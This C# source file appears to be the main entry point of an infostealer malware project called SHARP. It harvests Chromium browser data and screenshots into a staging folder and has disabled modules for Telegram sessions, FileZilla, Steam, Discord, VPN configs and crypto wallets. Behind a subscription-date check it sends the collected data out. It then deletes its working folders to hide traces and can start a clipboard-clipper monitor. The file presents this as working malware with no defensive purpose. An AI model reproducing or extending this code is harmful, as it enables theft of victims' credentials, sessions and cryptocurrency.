using System;
using System.IO;
using System.Threading.Tasks;

namespace SHARP
{
    class Program
    {
        static async Task Main()
        {
            try
            {
                string ExDir = Help.ExploitDir;
                Help.Start();
                Directory.CreateDirectory(Help.ExploitDir);
                await IP.ip();
                Help.checkSNG();

  /*
              
                await Task.Run(async () =>
                {
                    await SystemInfo.GetSystem(ExDir);
                });
                
                await Task.Run(async () =>
                {
                    await Files.GetFiles(ExDir);
                });

                await Task.Run(async () =>
                {
                    await ProcessList.WriteProcesses(ExDir);
                });

                await Task.Run(async () =>
                {
                    await Telegram.GetTelegramSessions(ExDir);
                });

                await Task.Run(async () =>
                {
                    await FileZilla.GetFileZilla(ExDir);
                });

                await Task.Run(async () =>
                {
                    await TotalCommander.Start(ExDir);
                });

                await Task.Run(async () =>
                {
                    await Steam.SteamGet(ExDir);
                });

                await Task.Run(async () =>
                {
                    await StartVPN.Start(ExDir);
                });

                await Task.Run(async () =>
                {
                    await Discord.Run(ExDir);
                });

                await Task.Run(async () =>
                {
                    await StartWallets.Start();
                });
                
                await Task.Run(async () =>
                {
                    await Browsers.GeckoBrowsers();
                });
                */
                await Task.Run(async () =>
                {
                    await Browsers.ChromiumBrowsers();
                });

                await Task.Run(async () =>
                {
                    await Screenchik.GetScreen(ExDir);
                });


                if (Help.CheckSUB(new DateTime(Config.year, Config.month, Config.day), DateTime.Now))
                {
                    try
                    {
                        await Otstuk.Run(Config.method);
                        Finish();
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine(ex);
                        Finish();
                    }
                }
                else
                {
                    Finish();
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine(ex);
                Finish();
            }
        }

        static void Finish() 
        {
            if (Config.cclipper)
            {
                Directory.Delete(Help.ExploitDir + "\\", true);
                Directory.Delete(Help.dir + "\\", true);
                Help.Stop();
                Monitor.run();
            }
            else
            {
                Directory.Delete(Help.ExploitDir + "\\", true);
                Directory.Delete(Help.dir + "\\", true);
                Help.Stop();
                Environment.Exit(0);
            }
        }
    }
}
